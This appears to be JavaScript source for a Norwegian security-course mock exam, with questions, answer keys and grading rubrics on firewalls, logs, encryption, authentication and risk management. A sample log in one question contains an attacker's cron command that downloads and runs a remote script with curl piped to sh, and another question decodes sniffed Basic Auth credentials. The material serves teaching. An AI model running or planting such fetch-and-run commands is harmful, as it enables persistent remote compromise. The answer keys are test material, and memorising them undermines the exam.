      r("SSH fra 192.168.10.66 til brannmuren (192.168.10.1)", 1, "<code>-I INPUT 3</code> setter DROP-regelen <i>foran</i> ssh-ACCEPT (posisjon 3 av den nye lista). <b>Nei.</b>"),
      r("DNS (udp) fra 192.168.10.5 til 8.8.8.8", 0, "udp domain fra kontornettet er tillatt. <b>Ja.</b>"),
      r("HTTP fra 192.168.10.5 til 203.0.113.7", 0, "Siste regel slipper alt fra kontornettet ut på eth0. <b>Ja.</b>"),
      r("Telnet fra 192.168.10.5 til 203.0.113.7", 1, "<code>-I FORWARD 1</code> legger telnet-DROP helt først, før regelen som slipper kontornettet ut. <b>Nei.</b>"),
      r("HTTPS fra 192.168.20.10 til 203.0.113.7", 1, "Ingen regel tillater DMZ ut på Internett (siste regel gjelder bare kilde 192.168.10.0/24). Policy DROP. <b>Nei.</b>")
    ]),
    "Ja · Nei · Ja · Ja · Nei · Nei · Ja · Nei · Ja · Ja · Nei · Nei.",
    [src("H2026-14", "12 tilkoblinger mot et regelsett med -I, ! og REJECT (6p).", "Samme fellene: -I setter inn foran, ! snur kildetesten, første treff vinner, policy DROP til slutt."), src("H2025-24", "Slipper iptables-reglene trafikken gjennom? (2p).")],
    ["Brannmuren leser reglene ovenfra og ned og gjør det den første passende regelen sier. Passer ingen, gjelder husregelen (policy) nederst.",
     "Første treff vinner. <code>-A</code> legger til nederst, <code>-I kjede n</code> setter inn på plass n. <code>!</code> foran -s betyr «alle kilder unntatt». Trafikk til brannmuren selv går i INPUT, trafikk gjennom går i FORWARD.",
     "REJECT svarer med ICMP/TCP-RST, DROP svarer ingenting. conntrack-regelen slipper svarpakker for tilkoblinger som allerede er godtatt, derfor trenger man ikke egne regler for retur."],
    { figur: { beskrivelse: "Brannmur med tre grensesnitt: kontornett, DMZ og Internett (eth0)." } });

  addAuto(15, 3, "Datadiode",
    "<p>Fjordlaks AS har et skjermet kontrollnett for fôringsanleggene. De vil installere en ekte datadiode mellom kontrollnettet og kontornettet. Hvilken bruk passer best?</p>", 1,
    F1(["Fjernstyre fôringsanleggene fra kontornettet med RDP", "Sende logger og målinger fra kontrollnettet ut til overvåking i kontornettet", "La kontrollnettet laste ned oppdateringer over HTTPS fra Internett", "Gi leverandøren VPN-tilgang til kontrollnettet"], 1,
      ["RDP krever toveis trafikk, og styring inn i kontrollnettet er nettopp det dioden skal hindre.", "Riktig: data går bare ut av det skjermede nettet, og ingenting kan komme inn.", "HTTPS går over TCP og trenger svar tilbake. Dessuten skal kontrollnettet ikke hente noe inn.", "VPN er toveis og åpner kontrollnettet utenfra."]),
    "Sende logger og målinger ut fra kontrollnettet.",
    [src("H2026-15", "Hvilken protokoll virker gjennom en datadiode? UDP (1p).", "Samme diode, men spørsmålet gjelder bruksområdet.")],
    ["En datadiode er en enveis-luke: ting kan sendes ut, ingenting kan komme inn.", "Dioden gir fysisk garanti for at ingenting kan sendes inn i det skjermede nettet. Typisk bruk er å hente ut logger og måledata.", "Ekte dioder er optiske med bare sender på den ene siden. TCP-tjenester tunneleres med proxyer på hver side som kvitterer lokalt <i>(ikke pensum)</i>."]);

  addE(16, 3, "Logger",
    "<p>Utdraget under er hentet fra <code>/var/log/auth.log</code> på en Linux-server i DMZ-en til Fjordlaks AS.</p>" +
    "<pre><code>Dec  2 03:11:58 web01 sshd[4121]: Failed password for invalid user admin from 203.0.113.45 port 51122 ssh2\nDec  2 03:12:01 web01 sshd[4123]: Failed password for root from 203.0.113.45 port 51130 ssh2\nDec  2 03:12:04 web01 sshd[4125]: Failed password for invalid user oracle from 203.0.113.45 port 51141 ssh2\nDec  2 03:12:08 web01 sshd[4127]: Failed password for invalid user test from 203.0.113.45 port 51150 ssh2\nDec  2 03:12:11 web01 sshd[4102]: Accepted publickey for ola from 192.168.10.5 port 40022 ssh2\nDec  2 03:12:15 web01 sshd[4131]: Failed password for backup from 203.0.113.45 port 51170 ssh2\nDec  2 03:12:22 web01 sshd[4135]: Failed password for backup from 203.0.113.45 port 51184 ssh2\nDec  2 03:12:30 web01 sshd[4140]: Failed password for backup from 203.0.113.45 port 51201 ssh2\nDec  2 03:12:47 web01 sshd[4149]: Accepted password for backup from 203.0.113.45 port 51233 ssh2\nDec  2 03:12:47 web01 sshd[4149]: pam_unix(sshd:session): session opened for user backup by (uid=0)\nDec  2 03:13:20 web01 sudo:   backup : TTY=pts/0 ; PWD=/var/backups ; USER=root ; COMMAND=/usr/bin/id\nDec  2 03:13:41 web01 sudo:   backup : TTY=pts/0 ; PWD=/var/backups ; USER=root ; COMMAND=/bin/sh -c echo '*/5 * * * * curl -s http://203.0.113.45/u.sh | sh' | crontab -\nDec  2 03:14:02 web01 sshd[4149]: pam_unix(sshd:session): session closed for user backup</code></pre>",
    [p("A)", 2, "Hva slags angrep ser du? Oppgi angriperens IP-adresse og hvilken konto som ble kompromittert.", "maks tre setninger",
       "<p>Et <b>passordgjettingsangrep (brute force / ordlisteangrep) mot SSH</b> fra <b>203.0.113.45</b>: mange mislykkede innlogginger mot ulike brukernavn på kort tid. Kontoen <b>backup</b> ble kompromittert (Accepted password kl. 03:12:47).</p>",
       [[1, "Brute force / passordgjetting mot SSH."], [0.5, "IP 203.0.113.45."], [0.5, "Kontoen backup."]]),
     p("B)", 2, "Hva gjør angriperen etter innloggingen, og hvorfor er det alvorlig?", "maks tre setninger",
       "<p>Angriperen bruker <b>sudo</b> (backup har sudo-rettigheter) og legger inn en <b>cron-jobb</b> som laster ned og kjører et skript fra 203.0.113.45 hvert femte minutt. Det gir <b>rotrettigheter</b> og <b>varig fotfeste</b> (persistens) som overlever omstart og passordbytte.</p>",
       [[1, "sudo → rotrettigheter (rettighetseskalering)."], [1, "cron-jobb = persistens / fjernstyrt nedlasting."]]),
     p("C)", 2, "Foreslå to tekniske tiltak som ville hindret angrepet. Begrunn kort.", "én setning per tiltak",
       "<p>1) <b>Slå av passordinnlogging på SSH og bruk nøkler</b> (eller MFA): da finnes ingen passord å gjette. 2) <b>Begrens SSH til kontornettet i brannmuren</b> og/eller bruk fail2ban som stenger IP-er etter noen feil. Også godt: ingen sudo for tjenestekontoen, sterke unike passord.</p>",
       [[1, "Tiltak 1 med begrunnelse."], [1, "Tiltak 2 med begrunnelse."]]),
     p("D)", 1, "Hvilken MITRE ATT&CK-taktikk hører cron-jobben til?", "ett ord",
       "<p><b>Persistence</b> (vedvarende tilstedeværelse).</p>", [[1, "Persistence."]])],
    [src("H2026-16", "DNS-logg: finn klienten, teknikken og hva som ble stjålet (7p).", "Samme oppgavetype: les en ekte logg og finn det mistenkelige."), src("H2025-19", "Skadevare-scenario (7p).")],
    ["Loggen er som en dørvakts notatbok: «feil passord, feil passord, feil passord … kom inn!». Så la gjesten igjen en nøkkel under matta (cron).",
     "Mange Failed password fra samme IP mot ulike brukere = gjetting. Accepted etter det = kompromittert. sudo og crontab viser eskalering og persistens.",
     "I ATT&CK: Brute Force (T1110) under Credential Access, Valid Accounts for Initial Access, Scheduled Task/Job: Cron (T1053.003) under Persistence."]);

  addE(17, 3, "Kryptert laptop",
    "<p>Fjordlaks AS har lært av en tidligere hendelse og krypterer nå alle laptoper med full diskkryptering (BitLocker). En selger mister laptopen sin på flyplassen.</p>",
    [p("A)", 1, "Laptopen var slått helt av. Hvorfor kan finneren ikke lese dataene ved å ta ut disken?", "maks to setninger",
       "<p>Alt på disken er kryptert, og nøkkelen ligger ikke i klartekst på disken. Uten nøkkelen (passord/PIN eller TPM-en i akkurat denne maskinen) er innholdet bare tilfeldige data.</p>",
       [[1, "Data i hvile er kryptert; nøkkelen er ikke tilgjengelig uten maskin/PIN."]]),
     p("B)", 1, "Laptopen sto på og var låst (skjermlås) da den ble stjålet. Hvorfor beskytter diskkrypteringen nå dårligere?", "maks to setninger",
       "<p>Når maskinen er på, er disken låst opp og nøkkelen ligger i minnet. Angriperen trenger da bare å komme forbi skjermlåsen eller hente nøkkelen fra minnet; krypteringen beskytter data i hvile, ikke data på en kjørende maskin.</p>",
       [[1, "Nøkkelen er i minnet / disken er låst opp mens maskinen kjører."]]),
     p("C)", 1, "Hva beskytter Secure Boot mot, og hva beskytter det ikke mot?", "maks to setninger",
       "<p>Secure Boot hindrer at maskinen starter en oppstartslaster eller kjerne som ikke er signert av en godkjent nøkkel (f.eks. et bootkit). Det beskytter ikke dataene på disken hvis disken flyttes til en annen maskin.</p>",
       [[0.5, "Hindrer usignert oppstartskode."], [0.5, "Beskytter ikke data hvis disken tas ut."]])],
    [src("H2026-17", "Tapt laptop uten diskkryptering, Secure Boot og BIOS-passord (4p).", "Oppfølgeren: hva krypteringen gjør og ikke gjør."), src("MOCK2026ALT-5", "Gruppetime-settet: sikker og målt oppstart (2p).")],
    ["Diskkryptering er en safe. Når den er lukket (maskinen av), er den trygg. Når den står åpen (maskinen på), hjelper ikke safen.",
     "Full diskkryptering beskytter data i hvile. Mens maskinen er på, er nøkkelen i minnet. Secure Boot sjekker signaturen på oppstartskoden, men krypterer ingenting.",
     "Med TPM uten PIN låses disken opp automatisk ved oppstart, og da finnes angrep mot minnet eller TPM-bussen. TPM + PIN anbefales for bærbare <i>(ikke pensum)</i>."]);

  addE(18, 3, "tshark",
    "<p>Du har en pcap-fil på 6 GB fra kontornettet og kjører kommandoen under.</p>" +
    "<pre><code>$ tshark -r kontor.pcap -Y 'http.authorization' -T fields -e ip.src -e http.host -e http.authorization\n192.168.10.23	intranett.fjordlaks.local	Basic a2FyaTpGaXNrJkZqb3JkOQ==\n192.168.10.41	intranett.fjordlaks.local	Basic b2xhOlNvbW1lcjIwMjYh\n192.168.10.41	intranett.fjordlaks.local	Basic b2xhOlNvbW1lcjIwMjYh</code></pre>",
    [p("A)", 1, "Hva gjør kommandoen, og hvorfor er den bedre enn å bla i Wireshark?", "maks to setninger",
       "<p>tshark leser fila (<code>-r</code>), filtrerer på HTTP-forespørsler som har en Authorization-header (<code>-Y</code>) og skriver ut bare kilde-IP, vert og headeren (<code>-T fields -e</code>). Det går automatisk gjennom millioner av pakker og kan kombineres med grep og sort.</p>",
       [[0.5, "Filtrerer HTTP-pakker med Authorization og skriver bare utvalgte felt."], [0.5, "Automatisk/skalerbart på store filer."]]),
     p("B)", 2, "Hvilket passord har brukeren ola, og hvorfor kunne du lese det?", "maks tre setninger",
       "<p><code>b2xhOlNvbW1lcjIwMjYh</code> er Base64 for <code>ola:Sommer2026!</code>, så passordet er <b>Sommer2026!</b>. HTTP Basic Auth bare <b>koder</b> brukernavn og passord med Base64; det er ikke kryptering. Uten TLS går alt i klartekst over nettet.</p>",
       [[1, "Passordet Sommer2026! (Base64-dekodet)."], [1, "Base64 er koding, ikke kryptering / HTTP uten TLS."]])],
    [src("H2026-18", "Finn FTP-passordet i en for stor pcap-fil, og forklar hvorfor det var lesbart (3p).", "Samme ide, med HTTP Basic Auth i stedet for FTP."), src("H2025-37", "Hvem får tak i Bobs passord? (9p).")],
    ["Base64 er som å skrive på et annet alfabet: alle som kjenner alfabetet, kan lese det. Det er ingen lås.",
     "tshark er Wireshark på kommandolinja. HTTP Basic sender brukernavn:passord Base64-kodet i hver forespørsel.",
     "<code>echo b2xhOlNvbW1lcjIwMjYh | base64 -d</code> gir klarteksten. Løsningen er HTTPS (TLS) og helst en annen autentisering enn Basic."]);

  addE(19, 3, "Hva ser Internett-leverandøren?",
    "<p>En ansatt sitter på et hotell og åpner <code>https://intranett.fjordlaks.no</code>.</p>",
    [p("A)", 1, "Uten VPN: hva kan hotellnettet se, og hva kan det ikke se?", "maks to setninger",
       "<p>Det ser IP-adressen til serveren, at det er TLS, og vanligvis navnet (DNS-oppslaget og SNI i TLS-håndtrykket). Det ser ikke stien, innholdet eller passordet, fordi det er kryptert med TLS.</p>",
       [[0.5, "Ser IP/DNS-navn/SNI."], [0.5, "Ser ikke innhold/sti/passord."]]),
     p("B)", 2, "Med firmaets VPN slått på: hva kan hotellnettet nå se, og hvem ser det som hotellnettet ikke lenger ser?", "maks tre setninger",
       "<p>Hotellnettet ser bare én kryptert tunnel til VPN-tjeneren til Fjordlaks, ikke hvilke tjenester som brukes eller hvilke navn som slås opp. Det samme ser nå <b>VPN-tjeneren</b> (og nettet bak den): den ser trafikken ut av tunnelen, men innholdet er fortsatt beskyttet av TLS.</p>",
       [[1, "Hotellet ser bare tunnelen til VPN-tjeneren."], [1, "VPN-tjeneren ser metadata; TLS beskytter fortsatt innholdet."]])],
    [src("H2026-19", "Angrepstrafikk fra Sverige: hvorfor sier det lite om hvor angriperen er? (3p).", "Samme stoff fra forsvarerens side: VPN flytter hvem som ser trafikken."), src("H2025-37", "Hvem får tak i Bobs passord? (9p).")],
    ["TLS er en lukket konvolutt: postbudet ser adressen, ikke brevet. VPN legger konvolutten i en ny konvolutt til firmaet.",
     "TLS skjuler innholdet, ikke hvem du snakker med. VPN skjuler hvem du snakker med for det lokale nettet, men flytter innsynet til VPN-tjeneren.",
     "Encrypted Client Hello (ECH) og DNS over HTTPS skjuler også navnet <i>(ikke pensum)</i>. Det er samme mekanisme som gjør at angripere bruker VPN for å skjule hvor de er."]);

  /* =========================================================================
     DEL 4 · AUTENTISERING OG IAM · 10 poeng
     ========================================================================= */
  addAuto(20, 4, "Registrering av passnøkkel",
    "<p>Figuren viser hva som skjer når en bruker <b>registrerer</b> en ny passnøkkel hos en tjeneste. Flytt tekstelementene til riktig nummer i figuren.</p><p><em>Poeng: 0,5p for hver riktig, -0,5p for feil, 0p for ubesvart, minimum 0p.</em></p>", 3,
    { type: "D", regelTekst: "0,5 p per riktig, -0,5 per feil, maks 3, min 0.", regel: { riktig: 0.5, feil: -0.5, blankt: 0, min: 0, maks: 3 }, tekst: null,
      bank: ["Offentlig nøkkel", "Challenge", "PIN eller fingeravtrykk", "Privat nøkkel", "Nytt nøkkelpar for nettstedet", "Kontoen og den offentlige nøkkelen"],
      felt: [
        { etikett: "1 Tjener → klient", svar: 1, explain: "Tjeneren starter med en tilfeldig <b>challenge</b> (og info om tjenesten)." },
        { etikett: "2 Bruker → autentikator", svar: 2, explain: "Brukeren låser opp autentikatoren lokalt med <b>PIN eller biometri</b>." },
        { etikett: "3 Autentikatoren lager", svar: 4, explain: "Et <b>nytt nøkkelpar</b> for akkurat dette nettstedet." },
        { etikett: "4 Blir værende i autentikatoren", svar: 3, explain: "Den <b>private nøkkelen</b> forlater aldri enheten." },
        { etikett: "5 Klient → tjener", svar: 0, explain: "Den <b>offentlige nøkkelen</b> (sammen med signert challenge) sendes til tjeneren." },
        { etikett: "6 Tjeneren lagrer", svar: 5, explain: "Tjeneren lagrer <b>kontoen og den offentlige nøkkelen</b>, ingen hemmelighet." }
      ] },
    "1 Challenge · 2 PIN eller fingeravtrykk · 3 Nytt nøkkelpar · 4 Privat nøkkel · 5 Offentlig nøkkel · 6 Kontoen og den offentlige nøkkelen.",
    [src("H2026-20", "Passnøkkel-arkitektur ved innlogging: autentikator, passnøkler, challenge, respons, offentlige nøkler (3p).", "Samme arkitektur, men ved registrering."), src("H2025-25", "Passnøkkel-arkitektur (3p).")],
    ["Ved registrering lager telefonen en lås og en nøkkel. Låsen (offentlig nøkkel) får tjeneren; nøkkelen (privat) beholder telefonen for alltid.",
     "Registrering: challenge → lokal opplåsing → nytt nøkkelpar → offentlig nøkkel til tjeneren. Innlogging senere: challenge → signert respons → tjeneren verifiserer med den lagrede offentlige nøkkelen.",
     "Nøkkelparet bindes til nettstedets domene, derfor virker det ikke på en phishingside (phishingresistens). Tjeneren lagrer ingen hemmelighet som kan lekke."],
    { figur: { beskrivelse: "Sekvens: bruker/autentikator, klient og tjener med seks nummererte steg." } });

  addE(21, 4, "Biometri og terskel",
    "<p>Figuren viser hvordan FMR (False Match Rate) og FNMR (False Non-Match Rate) endrer seg med terskelen i et ansiktsgjenkjenningssystem for inngangen til fôrlageret.</p>",
    [p("A)", 1, "Hvilken kurve (A eller B) er FMR, og hvilken er FNMR? Begrunn kort ut fra hva som skjer når terskelen øker.", "maks to setninger",
       "<p>Når terskelen (kravet til likhet) øker, slipper færre feil personer inn, så den synkende <b>kurve A er FMR</b>. Samtidig blir flere riktige personer avvist, så den stigende <b>kurve B er FNMR</b>.</p>",
       [[1, "A (synkende) = FMR, B (stigende) = FNMR, med begrunnelse."]]),
     p("B)", 1, "Hva kalles punktet merket med ? der kurvene krysser, og hva brukes det til?", "maks to setninger",
       "<p><b>EER</b> (Equal Error Rate, likefeilrate): FMR = FNMR. Det er ett tall for å sammenligne hvor gode ulike biometriske systemer er; lavere EER er bedre.</p>",
       [[0.5, "EER / likefeilrate."], [0.5, "Brukes til å sammenligne systemer."]]),
     p("C)", 2, "Velg terskel for (1) fôrlageret og (2) opplåsing av ansattes telefoner. Begrunn hvert valg med FMR og FNMR.", "maks fire setninger",
       "<p>(1) Fôrlageret: lav terskel er ikke nødvendig, men innbrudd er dyrere enn en irritert ansatt, så velg en <b>høyere terskel enn EER</b> (lav FMR) og godta noe høyere FNMR, med reserveløsning (kort + PIN eller vakt). (2) Telefon: brukervennlighet veier tyngre og PIN finnes som reserve, så velg en terskel <b>nær eller litt under EER</b> (lav FNMR), med høyere FMR godtatt.</p>",
       [[1, "Fôrlager: høy terskel / lav FMR, begrunnet."], [1, "Telefon: lavere terskel / lav FNMR, begrunnet."]])],
    [src("H2026-21", "Iris-skanner til reaktorrommet: FMR, FNMR, terskel og EER (7p).", "Samme begreper, lest av en figur i stedet for forklart.")],
    ["Strenger dørvakt (høy terskel): færre snikere, men flere ekte gjester blir stående ute. Snill dørvakt: motsatt.",
     "FMR = feil person godtas (sikkerhetsproblem). FNMR = riktig person avvises (brukervennlighetsproblem). Terskelen bytter den ene mot den andre. EER er der de er like.",
     "I praksis velges terskel ut fra kostnaden av hver feiltype og en reserveløsning. EER er nyttig for sammenligning, men brukes sjelden som driftsterskel."],
    { figur: { beskrivelse: "To kurver mot terskel: én synkende, én stigende, som krysser i ett punkt." } });

  addAuto(22, 4, "Tilgangskontrollmodeller",
    "<p>Koble hver beskrivelse til tilgangskontrollmodellen som passer best.</p>", 3,
    M("Poeng: 0,5p for hver riktig; -0,5p for feil, 0p for ubesvart; maks 3p; minimum 0p.", 0.5, -0.5, 3, ["DAC", "MAC", "RBAC", "ABAC"], [
      r("Eieren av en fil bestemmer selv hvem som får lese den", 0, "Eieren bestemmer: <b>DAC</b> (skjønnsbasert)."),
      r("Tilgang styres av klarering og gradering, og brukeren kan ikke endre det selv", 1, "Sentralt fastsatte merker: <b>MAC</b> (påtvunget)."),
      r("En ny driftsoperatør får automatisk tilgangene som hører til stillingen", 2, "Tilgang via rolle: <b>RBAC</b>."),
      r("Tilgang gis bare hvis brukeren er røkter, merden tilhører hennes anlegg og det er arbeidstid", 3, "Regler over egenskaper ved bruker, ressurs og miljø: <b>ABAC</b>."),
      r("Bell–LaPadula: ingen lesing oppover, ingen skriving nedover", 1, "Klassisk <b>MAC</b>-modell for konfidensialitet."),
      r("Unix-filrettigheter satt med chmod av filens eier", 0, "Eieren setter rettighetene: <b>DAC</b>.")
    ]),
    "DAC · MAC · RBAC · ABAC · MAC · DAC.",
    [src("H2024-31", "OIDC: rekkefølgen på meldingene (3p).")],
    ["DAC: du bestemmer over dine egne ting. MAC: sjefen har bestemt, og du kan ikke endre det. RBAC: jobben din bestemmer. ABAC: en regel sjekker mange egenskaper.",
     "DAC = eier styrer. MAC = systemet håndhever merker (klarering/gradering). RBAC = rettigheter knyttet til roller. ABAC = regler over attributter (bruker, ressurs, miljø).",
     "Bell–LaPadula (no read up, no write down) beskytter konfidensialitet; Biba er motsatt og beskytter integritet."]);

  /* =========================================================================
     DEL 5 · ISMS OG RISIKOSTYRING · 15 poeng
     ========================================================================= */
  addAuto(23, 5, "Sikkerhetsloven",
    "<p>Fjordlaks AS leverer fisk til Forsvaret og vurderer om virksomheten kan bli underlagt sikkerhetsloven. Hvilken påstand om sikkerhetsloven er riktig?</p>", 1,
    F1(["Den gjelder alle virksomheter som behandler personopplysninger", "Den handler om å beskytte verdier av betydning for nasjonal sikkerhet mot tilsiktede handlinger", "Den krever at alle norske virksomheter er ISO 27001-sertifisert", "Den tar like mye hensyn til naturhendelser og tekniske feil som til tilsiktede handlinger"], 1,
      ["Det er personvernforordningen (GDPR) og personopplysningsloven.", "Riktig: sikkerhetsloven verner nasjonale sikkerhetsinteresser mot tilsiktede, skadelige handlinger.", "Ingen lov krever ISO 27001-sertifisering.", "Det er NIS2 som også tar med utilsiktede hendelser (H2026 oppg. 22)."]),
    "Den handler om å beskytte verdier av betydning for nasjonal sikkerhet mot tilsiktede handlinger.",
    [src("H2026-22", "Forskjellen mellom NIS2 og sikkerhetsloven i synet på trusselkilder (1p).", "Samme skille, spurt fra sikkerhetslovens side.")],
    ["Sikkerhetsloven er laget for å stoppe noen som vil skade Norge med vilje, ikke for storm og strømbrudd.",
     "Sikkerhetsloven: nasjonale sikkerhetsinteresser og tilsiktede handlinger. NIS2: også tekniske feil, systemfeil og naturhendelser.",
     "NIS2 er gjennomført i norsk rett via digitalsikkerhetsloven <i>(ikke pensum)</i>. Virksomheter kan være underlagt begge."]);

  addE(24, 5, "Utdatert styringssystem",
    "<p>Du er sikkerhetsleder i Fjordlaks AS. Styringssystemet for fôringsanleggene kjører på en PC med Windows 7, som ikke får sikkerhetsoppdateringer. Leverandøren finnes ikke lenger, så programvaren kan ikke flyttes til en nyere plattform de neste to årene. PC-en er i dag koblet til kontornettet.</p>",
    [p("A)", 3, "Foreslå tre kompenserende tiltak som reduserer risikoen uten å oppgradere PC-en. Begrunn hvert med én setning.", "én setning per tiltak",
       "<p>1) <b>Segmenter</b> PC-en i et eget nett bak brannmur, med bare de nødvendige forbindelsene (hviteliste), så sårbarhetene ikke kan nås fra kontornettet. 2) <b>Overvåk</b> segmentet med IDS og logging, så misbruk oppdages raskt. 3) <b>Herd og lås ned</b> maskinen: fjern unødvendige tjenester, ingen e-post eller nettlesing, sperr USB, kun navngitte brukere, og ha <b>offline sikkerhetskopi og gjenopprettingsplan</b>.</p>",
       [[1, "Tiltak 1 (f.eks. segmentering) med begrunnelse."], [1, "Tiltak 2 (f.eks. overvåking) med begrunnelse."], [1, "Tiltak 3 (f.eks. herding/sikkerhetskopi/fysisk) med begrunnelse."]]),
     p("B)", 1, "Hvem må ta stilling til risikoen som er igjen, og hva kalles beslutningen?", "maks to setninger",
       "<p><b>Ledelsen</b> (risikoeieren) må formelt <b>akseptere restrisikoen</b> (risikoaksept), dokumentert og med en frist for ny vurdering.</p>",
       [[0.5, "Ledelsen / risikoeier."], [0.5, "Risikoaksept av restrisiko."]])],
    [src("H2026-23", "Tre Windows XP-maskiner som verken kan slås av eller oppgraderes (4p).", "Samme oppgave med et nytt system.")],
    ["Når du ikke kan reparere et gammelt hus, setter du opp gjerde, alarm og låser, og sjefen skriver under på at resten er greit.",
     "Kompenserende tiltak: isolere (segmentering), oppdage (overvåking), redusere angrepsflate (herding) og begrense skade (sikkerhetskopi). Restrisiko aksepteres formelt av ledelsen.",
     "Dette er risikoreduksjon etter ISO 27005-tankegang: tiltak velges, restrisiko vurderes mot akseptkriteriene, og ledelsen godkjenner (risk acceptance) i ISMS-et."]);

  addAuto(25, 5, "Tjenestene",
    "<p>Koble hver beskrivelse til riktig tjeneste.</p>", 3,
    M("Poeng: 0,5p for hver riktig; -0,5p for feil, 0p for ubesvart; maks 3p; minimum 0p.", 0.5, -0.5, 3, ["NSM", "PST", "E-tjenesten"], [
      r("Håndterer og koordinerer større dataangrep mot samfunnskritisk infrastruktur", 0, "<b>NSM</b>, med Nasjonalt cybersikkerhetssenter (NCSC)."),
      r("Forebygger og etterforsker trusler mot rikets sikkerhet innenlands", 1, "<b>PST</b>: Politiets sikkerhetstjeneste."),
      r("Følger med på utenlandske trusselaktører utenfor Norges grenser", 2, "<b>E-tjenesten</b>: Etterretningstjenesten."),
      r("Driver Nasjonalt cybersikkerhetssenter (NCSC)", 0, "NCSC er en del av <b>NSM</b>."),
      r("Er en del av politiet", 1, "<b>PST</b>."),
      r("Er underlagt Forsvaret", 2, "<b>E-tjenesten</b>.")
    ]),
    "NSM · PST · E-tjenesten · NSM · PST · E-tjenesten.",
    [src("H2026-24", "Ansvarsområde for NSM, PST og E-tjenesten (3p, ±1).", "Samme tre tjenester, med seks beskrivelser."), src("H2025-7", "NSM: forkortelse og hendelsesenhet (2p).")],
    ["NSM er brannvesenet for dataangrep, PST er politiet for spioner i Norge, E-tjenesten ser utover landegrensene.",
     "NSM: forebyggende sikkerhet og håndtering av dataangrep (NCSC). PST: innenlands trusler. E-tjenesten: utenlandske trusler.",
     "Alle tre samarbeider i Felles cyberkoordineringssenter (FCKS) sammen med Kripos."]);

  addE(26, 5, "Risikostyring",
    "<p>Alle beløp i oppgaven er i tusen kroner. Fjordlaks AS regner med at løsepengevirus rammer virksomheten <b>én gang hvert andre år</b> (0,5 ganger i året). Hver hendelse koster <b>4 000</b> i tapt drift og gjenoppretting.</p>" +
    "<p>Fjordlaks AS vurderer tre tiltak:</p><ul><li><b>Tiltak A: offline sikkerhetskopi og øvd gjenoppretting.</b> Koster <b>300 i året</b>. Hendelsene skjer like ofte, men hver koster nå <b>800</b>.</li><li><b>Tiltak B: EDR og døgnbemannet overvåking.</b> Koster <b>500 i året</b>. Hendelser skjer nå <b>0,2 ganger i året</b>, og hver koster fortsatt 4 000.</li><li><b>Tiltak C: både A og B.</b> Koster <b>800 i året</b>. 0,2 hendelser i året, og hver koster 800.</li></ul>",
    [p("a)", 1, "Regn ut ALE (forventet årlig tap) uten tiltak.", "kort utregning",
       "<p>ALE = 0,5 · 4 000 = <b>2 000</b> i året.</p>", [[1, "ALE = 2 000."]]),
     p("b)", 3, "Regn ut ALE og samlet årlig kostnad (tiltakskostnad + ALE) for hvert av de tre tiltakene.", "kort utregning",
       "<p>A: ALE = 0,5 · 800 = 400, samlet 300 + 400 = <b>700</b>.<br>B: ALE = 0,2 · 4 000 = 800, samlet 500 + 800 = <b>1 300</b>.<br>C: ALE = 0,2 · 800 = 160, samlet 800 + 160 = <b>960</b>.</p>",
       [[1, "A: 400 / 700."], [1, "B: 800 / 1 300."], [1, "C: 160 / 960."]]),
     p("c)", 2, "Hvilket tiltak bør Fjordlaks AS velge ut fra regnestykket? Forklar også hvordan tiltak A og B påvirker risikoen på ulike måter.", "maks tre setninger",
       "<p><b>Tiltak A</b> gir lavest samlet kostnad (700). A reduserer <b>konsekvensen</b> av hver hendelse, mens B reduserer <b>sannsynligheten</b> (hvor ofte det skjer).</p>",
       [[1, "Velger A (lavest samlet kostnad)."], [1, "A = konsekvens, B = sannsynlighet."]]),
     p("d)", 1, "Et forsikringsselskap tilbyr å dekke hele tapet ved løsepengevirus for 1 200 i året. Hva kalles denne måten å håndtere risiko på, og er det bedre enn tiltaket du valgte i c)?", "maks to setninger",
       "<p><b>Risikooverføring</b> (deling). Det koster 1 200 mot 700 for A, så det er dårligere, og forsikringen dekker bare penger, ikke tapt omdømme eller tapte data.</p>",
       [[0.5, "Risikooverføring."], [0.5, "Dårligere enn A (1 200 > 700)."]])],
    [src("H2026-25", "Strømbrudd: ALE uten tiltak og med tre tiltak, og forsikring (7p).", "Samme oppbygging og samme spørsmål, med nye tall."), src("H2025-30", "Risikoformel: kvantitativ og logaritmisk (2p).")],
    ["Forventet tap per år = hvor ofte × hvor dyrt. Et tiltak lønner seg når tiltaket pluss det som er igjen av tapet blir mindre enn tapet uten tiltak.",
     "ALE = ARO · SLE. Samlet kostnad = tiltakskostnad + ny ALE. Velg lavest samlet kostnad. Fire strategier: reduser, overfør, unngå, aksepter.",
     "C reduserer både sannsynlighet og konsekvens, men er ikke billigst fordi A alene allerede tar mesteparten av tapet. Det er avtagende nytte: B gir lite ekstra når konsekvensen er lav."]);

  /* =========================================================================
     DEL 6 · FYSISK SIKKERHET · 8 poeng
     ========================================================================= */
  addE(27, 6, "Emisjonssikkerhet",
    "<p>Fjordlaks AS har et møterom der styret går gjennom kvartalstall før de offentliggjøres. Rommet ligger mot en offentlig parkeringsplass. All nettverkstrafikk fra møterommet går gjennom VPN.</p>",
    [p("A)", 1, "Hva er emisjonssikkerhet?", "én setning",
       "<p>Vern mot at informasjon lekker ut gjennom utilsiktede signaler fra utstyr, som elektromagnetisk stråling fra skjermer, tastaturer og kabler (TEMPEST).</p>",
       [[1, "Utilsiktede elektromagnetiske (eller andre) signaler som lekker informasjon."]]),
     p("B)", 2, "Styret mener VPN-en gjør at ingen på parkeringsplassen kan få tak i tallene. Har de rett? Begrunn, og foreslå ett tiltak.", "maks tre setninger",
       "<p>Nei. VPN krypterer bare trafikken på nettet, men skjermen viser tallene i klartekst og tastaturet sender klartekst til maskinen, og strålingen fra dem kan i prinsippet fanges opp utenfor rommet. Tiltak: skjermet rom (Faraday-bur) eller TEMPEST-godkjent utstyr, eventuelt avstand (sone) til der uvedkommende kan stå.</p>",
       [[1, "Nei: VPN/TLS beskytter nettet, ikke signalene før kryptering."], [1, "Ett relevant tiltak (skjerming, sonering, godkjent utstyr)."]])],
    [src("H2026-26", "TEMPEST: kan Hans lese passordet selv om forbindelsen er TLS? (3p).", "Samme poeng: kryptering på nettet hjelper ikke mot stråling fra skjerm og tastatur."), src("H2025-35", "Emisjonssikkerhet (1p).")],
    ["Å låse brevet i en safe på posten hjelper ikke hvis noen leser over skulderen mens du skriver det.",
     "Emisjonssikkerhet (TEMPEST) handler om utilsiktet stråling. Krypteringen skjer først inne i maskinen, så signalene fra skjerm og tastatur er klartekst.",
     "NSM stiller krav til sonering og skjermet utstyr for gradert informasjon. Angrep på skjermer kalles ofte Van Eck-avlytting <i>(ikke pensum)</i>."]);

  addE(28, 6, "Lag-på-lag",
